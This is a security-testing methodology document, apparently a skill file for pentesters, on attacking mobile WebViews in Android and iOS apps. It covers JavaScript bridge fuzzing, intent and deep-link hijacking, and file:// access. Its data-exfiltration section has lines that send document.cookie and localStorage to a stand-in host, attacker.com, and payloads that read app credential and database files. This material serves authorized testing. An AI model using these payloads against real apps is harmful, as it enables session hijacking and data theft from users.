---
name: mobile-webview-security
aliases: ["mobile-webview-security"]
category: vulnerabilities
description: Mobile WebView security testing methodology — JavaScript bridge exploitation, intent/scheme hijacking, local file access via loadUrl/loadData, cookie and localStorage theft, and platform-specific WebView attacks across Android (WebView/JsBridge) and iOS (WKWebView/WKScriptMessageHandler)
depends_on: [xss, business-logic]
---

# Mobile WebView Security

WebView components embed web content inside native mobile applications. They're the most common attack surface in mobile apps because they bridge the sandboxed web world with the privileged native world. A single unchecked JavaScript bridge call can bypass every native permission gate — turning a reflected XSS in an ad-loaded page into camera access, contact theft, or arbitrary native code execution.

## The WebView Attack Surface Model

```
┌──────────────────────────────────────┐
│ Native App (full permissions)          │
│  ┌────────────────────────────────┐   │
│  │ WebView Container               │   │
│  │  ┌──────────────────────────┐  │   │
│  │  │ Loaded Web Content        │  │   │
│  │  │ (attacker-controlled URL,  │  │   │
│  │  │  compromised ad network,   │  │   │
│  │  │  stored XSS in app content)│  │   │
│  │  └──────┬───────────────────┘  │   │
│  │         │ JavaScript Bridge     │   │
│  │         ▼                       │   │
│  │  Native Handler Methods         │   │
│  └────────┬───────────────────────┘   │
│           │                            │
│  Native Permissions:                    │
│  Camera, Location, Contacts, Files, SMS │
└──────────────────────────────────────┘
```

If the JavaScript bridge doesn't validate origin, parameters, or call frequency → XSS in any loaded page equals native compromise.

## Phase 1: WebView Component Identification

### Static Analysis — Find WebView Usage

```bash
# Android - grep for WebView instantiation
grep -rn 'WebView\|webView\|webview' --include='*.java' --include='*.kt' .
grep -rn 'addJavascriptInterface\|@JavascriptInterface' --include='*.java' --include='*.kt' .
grep -rn 'loadUrl\|loadData\|loadDataWithBaseURL\|evaluateJavascript' --include='*.java' --include='*.kt' .

# iOS - grep for WKWebView
grep -rn 'WKWebView\|wkWebView\|webView' --include='*.swift' --include='*.m' .
grep -rn 'WKUserContentController\|addScriptMessageHandler' --include='*.swift' --include='*.m' .
grep -rn 'evaluateJavaScript' --include='*.swift' --include='*.m' .

# React Native - WebView component
grep -rn 'react-native-webview\|WebView.*source' --include='*.js' --include='*.tsx' --include='*.jsx' .

# Flutter - webview_flutter
grep -rn 'webview_flutter\|WebView(' --include='*.dart' .

# Cordova / PhoneGap / Ionic
grep -rn 'cordova-plugin\|InAppBrowser' --include='*.js' --include='*.xml' .
```

### Dynamic Analysis — Find Loaded URLs

```bash
# Capture all URLs loaded in WebViews via proxy
# Set device proxy to Burp/Mitmproxy at 192.168.x.x:8080
# Filter for WebView traffic:
# - HTTP requests from the app package
# - file:// URLs (loading local content)
# - http:// URLs (loading remote content — BIG RED FLAG)

# Android logcat during app use
adb logcat | grep -i 'webview\|chromium\|loadUrl\|console'

# iOS with device console
# Xcode → Window → Devices and Simulators → Open Console
# Filter: "WebView", "WKWebView", "JavaScript"
```

### Map WebView Sources

For each WebView, classify the source of loaded content:

| Source Type | Risk | Example |
|------------|------|---------|
| `file:///android_asset/` or local bundle | Medium | Local HTML/JS in app assets |
| `http://` (not HTTPS) | HIGH | Remote content, MITM-able |
| User-controlled URL (scheme handler) | CRITICAL | `myapp://open?url=<user_input>` |
| Ad network content | HIGH | Third-party JS in same WebView context |
| Deep link → WebView load | CRITICAL | `myapp://page?url=https://evil.com` |
| About:blank → loadData | Medium | Dynamically generated content |

## Phase 2: JavaScript Bridge Exploitation

### Bridge Discovery

```bash
# Android: Enumerate all JavaScript interfaces
# Decompile APK: jadx application.apk
# Search for @JavascriptInterface annotations
# Or: adb logcat + grep for bridge method names during normal app use

# In the WebView console (if debugging enabled):
# List all properties of the bridge object
javascript:console.log(Object.keys(window));  // Dump all globals
javascript:console.log(Object.getOwnPropertyNames(window.AndroidBridge || window.bridge));

# iOS: WKScriptMessageHandler registration
# Search decompiled app for: add(_:name:) with userContentController
# Example: userContentController.add(self, name: "nativeBridge")

# React Native: Look for postMessage or onMessage props on WebView
# <WebView onMessage={(e) => nativeHandler(e.nativeEvent.data)} />
```

### Android @JavascriptInterface — Parameter Injection

```java
// Native code:
public class JsBridge {
    @JavascriptInterface
    public void openUrl(String url) {
        Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
        startActivity(intent);  // Opens ANY URI intent
    }
    // Registered as: webView.addJavascriptInterface(new JsBridge(), "NativeBridge");
}

// Injected JavaScript:
NativeBridge.openUrl("file:///data/data/com.app/shared_prefs/creds.xml");
NativeBridge.openUrl("content://com.android.contacts/contacts");
NativeBridge.openUrl("intent://example.com/#Intent;scheme=http;end");
// If url parameter isn't validated → open any intent, access any content provider
```

```bash
# Test parameter injection on ALL bridge methods
# If the bridge method signature is: void transfer(String to, String amount)
# Test types: empty, null, negative, extremely long, special chars, intent URIs

# Generate bridge fuzzing payload:
cat << 'EOF' > bridge_fuzz.js
const methods = ['transfer', 'openUrl', 'getData', 'sendMessage', 'readFile'];
const payloads = [
    '', 'null', 'undefined', '-1', '99999999999999999999',
    '../', 'file:///etc/hosts', 'javascript:alert(1)',
    'intent://#Intent;package=com.android.settings;end',
    'content://com.android.contacts/contacts',
    'tel://911', 'sms://5551234?body=owned',
    'a'.repeat(10000), '%00', '\n\r', '${7*7}',
    '{"$where":"1==1"}', '<script>alert(1)</script>'
];

methods.forEach(method => {
    payloads.forEach(payload => {
        try {
            window.NativeBridge[method](payload);
        } catch(e) {
            console.log(`[FUZZ] ${method}(${JSON.stringify(payload)}) → ${e.message}`);
        }
    });
});
EOF
```

### iOS WKScriptMessageHandler

```swift
// Native Swift:
func userContentController(_ userContentController: WKUserContentController,
                           didReceive message: WKScriptMessage) {
    if message.name == "callback" {
        let body = message.body as? [String: Any]
        handleCallback(body?["url"] as? String ?? "")
    }
}

// Injected JavaScript:
window.webkit.messageHandlers.callback.postMessage({
    url: "file:///var/mobile/Containers/Data/Application/.../Documents/secrets.db"
});
// If handleCallback opens the URL → file access
```

```bash
# iOS bridge fuzzing:
# window.webkit.messageHandlers.HANDLER_NAME.postMessage(PAYLOAD)
# Payloads: recursive objects, large arrays, unexpected types
window.webkit.messageHandlers.callback.postMessage({toString: function(){return "evil"}});
window.webkit.messageHandlers.callback.postMessage([...Array(10000).keys()]);
window.webkit.messageHandlers.callback.postMessage(null);
window.webkit.messageHandlers.callback.postMessage(undefined);
window.webkit.messageHandlers.callback.postMessage(NaN);
```

## Phase 3: URL & Scheme Manipulation

### Android Intent Scheme Hijacking

```bash
# If WebView loads attacker-controlled URLs and the app has intent filters:
# <intent-filter>
#   <action android:name="android.intent.action.VIEW"/>
#   <data android:scheme="myapp" android:host="*"/>
# </intent-filter>

# Test: Does a webpage loaded in the WebView trigger app intents?
# In the WebView (via XSS or controlled content):
location.href = "intent://evil.com/#Intent;scheme=http;package=com.android.chrome;end";
location.href = "market://details?id=com.evil.app";
location.href = "tel://911";
location.href = "sms://5551234?body=pwned";
```

### Deep Link Parameter Injection

```bash
# Deep link that opens a URL in WebView:
# myapp://web?url=https://trusted-partner.com
# Test: myapp://web?url=https://evil.com
# Test: myapp://web?url=file:///data/data/com.app/shared_prefs/config.xml
# Test: myapp://web?url=javascript:alert(document.cookie)

# If the app validates host but not scheme:
# myapp://web?url=data:text/html,<script>steal(document.cookie)</script>
# myapp://web?url=about:blank  (then inject via other means)
```

### File Protocol Access

```bash
# Test if WebView allows file:// protocol:
# If WebView's WebSettings.allowFileAccess = true (default before API 29):
location.href = "file:///data/data/com.app/shared_prefs/AppPrefs.xml";
location.href = "file:///data/data/com.app/databases/user.db";

# Even without allowFileAccess, if WebView loads from file:///android_asset/:
# Access other asset files:
fetch("file:///android_asset/www/config.json").then(r => r.text());

# Test for symbolic link following in assets:
# If app has symbolic links in assets dir → directory traversal
```

## Phase 4: WebView Settings Exploitation

### Android WebSettings Audit

```bash
# Decompile and check WebView configuration:
grep -A 20 'getSettings()' decompiled_source/*.java

# Dangerous settings:
# .setJavaScriptEnabled(true)          — (obvious, but required for bridges)
# .setAllowFileAccess(true)            — allows file:// URLs
# .setAllowFileAccessFromFileURLs(true) — file:// page can access other files
# .setAllowUniversalAccessFromFileURLs(true) — file:// page can access any origin
# .setDomStorageEnabled(true)          — localStorage/cookies shared with native
# .setSavePassword(true)               — password saving (deprecated but still used)
# .setAllowContentAccess(true)         — content:// URIs
# .setMixedContentMode(MIXED)          — HTTP content in HTTPS page

# Test each permission via injected JS in the WebView:
# If allowFileAccess → load file:// URLs
# If allowContentAccess → load content:// URIs
# If allowUniversalAccessFromFileURLs → file:// HTML can make XHR to any origin
```

### iOS WKWebView Configuration

```bash
# Check Info.plist for:
# NSAppTransportSecurity → NSAllowsArbitraryLoads → true (disables ATS)
# NSAppTransportSecurity → NSAllowsArbitraryLoadsInWebContent → true

# Check for custom WKWebViewConfiguration:
grep -rn 'WKWebViewConfiguration\|preferences\|setValue.*forKey' --include='*.swift' --include='*.m' .
```

## Phase 5: Data Exfiltration from WebView

### Cookie & Storage Theft

```bash
# WebView cookies are shared with the app's HTTP cookie storage
# → XSS in WebView = theft of all app cookies including auth tokens

# Exfiltrate via JavaScript bridge:
# If bridge has a method that sends data to native (logging, analytics, error reporting):
NativeBridge.logEvent(JSON.stringify({cookies: document.cookie}));

# Exfiltrate via URL navigation:
location.href = "https://attacker.com/c?" + encodeURIComponent(document.cookie);

# Exfiltrate via intent (Android):
document.location = "intent://attacker.com/#Intent;scheme=http;end;" +
    "#Intent;S.browser_fallback_url=https://attacker.com/c?" +
    encodeURIComponent(document.cookie) + ";end";

# Exfiltrate localStorage:
for (let key in localStorage) {
    NativeBridge.sendAnalytics(JSON.stringify({k: key, v: localStorage[key]}));
}
```

### Screenshot Capture

```bash
# WebView renders to the app — can you capture app screens?
# Using html2canvas or native bridge:
NativeBridge.takeScreenshot();  // If bridge exposes screenshot API

# Capture via shared render surface:
# Android: WebView.getDrawingCache() if drawing cache enabled
# iOS: WKWebView.takeSnapshot(with:completionHandler:)
```

## Phase 6: Platform-Specific Attacks

### Android: Chrome WebView DevTools

```bash
# If WebView debugging is enabled (WebView.setWebContentsDebuggingEnabled(true)):
# 1. Connect device via USB
# 2. Open chrome://inspect in Chrome desktop
# 3. Find the app's WebView under "Remote Target"
# 4. Full DevTools access → inspect DOM, run JS in console, view network

# Check debug flag:
adb shell cat /proc/net/unix | grep chrome_devtools

# In decompiled code:
grep -rn 'setWebContentsDebuggingEnabled\|WEB_CONTENTS_DEBUGGING' decompiled_source/
```

### Android: WebView Intents in Web Content

```bash
# If WebView doesn't override shouldOverrideUrlLoading():
# Links in the WebView that use intent:// URLs will be processed by Android
<a href="intent://scan/#Intent;scheme=zxing;package=com.google.zxing.client.android;end">Scan</a>

# Test all intent scheme attacks:
intent://#Intent;component=com.android.settings/.Settings;end
intent://#Intent;action=android.intent.action.VIEW;end
```

### iOS: WKWebView CORS & Origin Issues

```bash
# WKWebView enforces CORS, but with quirks:
# - file:// origins get null origin → some servers accept null
# - Custom scheme handlers (myapp://) may bypass CORS
# - WKWebView handles cookies differently from Safari

# Test: null origin XHR from WebView loaded with file://
fetch("https://api.target.com/user/data", {credentials: "include"})
    .then(r => r.json()).then(j => NativeBridge.sendData(JSON.stringify(j)));
# If API allows null origin → data exfiltration
```

### iOS: Universal Link Bypass

```bash
# Universal Links normally open in Safari, not the app
# But if the app also registers a custom URL scheme:
# myapp:// → intercepted by app, loads attacker URL in WebView
# Test: Can you redirect from a Universal Link to a custom scheme?
# https://target.com/universal-link → 302 → myapp://dangerous?url=...
```

## Testing Methodology

### Phase 1: WebView Discovery
- [ ] Identify all WebView instances via static analysis
- [ ] Map URL sources (hardcoded, config, user-controlled, deep link)
- [ ] Enumerate JavaScript bridge methods and their parameters
- [ ] Determine WebView settings (file access, JS enabled, debugging)

### Phase 2: Bridge Exploitation
- [ ] Fuzz all bridge methods with type confusion payloads
- [ ] Test parameter injection (paths, intents, schemes, special characters)
- [ ] Test method overload: call bridge method at extreme rate
- [ ] Test bridge bypass: does the bridge validate the calling origin?

### Phase 3: URL Manipulation
- [ ] Test deep link → WebView URL parameter injection
- [ ] Test file:// protocol access (Android < API 29 default: enabled)
- [ ] Test intent:// scheme from loaded web content
- [ ] Test javascript: URL execution in WebView context

### Phase 4: Data Exfiltration
- [ ] Test cookie/localStorage access from WebView
- [ ] Test file access via bridge or URL schemes
- [ ] Test native permission escalation via bridge methods

### Phase 5: Platform-Specific
- [ ] Android: WebView debugging enabled? chrome://inspect
- [ ] Android: WebSettings audit (file access, JS, DOM storage)
- [ ] iOS: WKWebView CORS behavior with custom schemes
- [ ] iOS: Universal Link → custom scheme redirect chains

## Validation

- **Bridge exploited**: JavaScript called a native method with attacker-controlled parameters
- **Permission escalated**: WebView content accessed native permission without user consent
- **Data exfiltrated**: App cookies, localStorage, or files stolen through WebView
- **Intent hijacked**: Attacker URL caused navigation to attacker-controlled intent

## Pro Tips

1. Every `@JavascriptInterface` method is a native RCE candidate — the interface IS the trust boundary
2. Android `allowFileAccess` defaults to `true` on API < 29 — millions of apps are vulnerable
3. adb logcat with `WebView` filter is the fastest dynamic analysis — reveals loaded URLs, errors, bridge calls in real time
4. `setAllowUniversalAccessFromFileURLs(true)` is the "keys to the kingdom" setting — file:// pages can XHR to any origin, bypassing all CORS
5. The most common bridge bug: no origin validation — the bridge doesn't check which page is calling it, so any page loaded in the WebView can call all native methods
6. Deep links that pass URL parameters directly to `webView.loadUrl()` without validation are the #1 entry point for WebView compromise
7. React Native's WebView `onMessage` and `postMessage` bridge is just as dangerous as native bridges — but developers often treat it as "just a React component" and skip validation
8. Intent URL schemes (`intent://`) allow WebView content to trigger arbitrary Android intents — this is the WebView equivalent of SSRF on Android

## See also

- `mobile-runtime-instrumentation`
- `mobile-deep-link-hijacking`
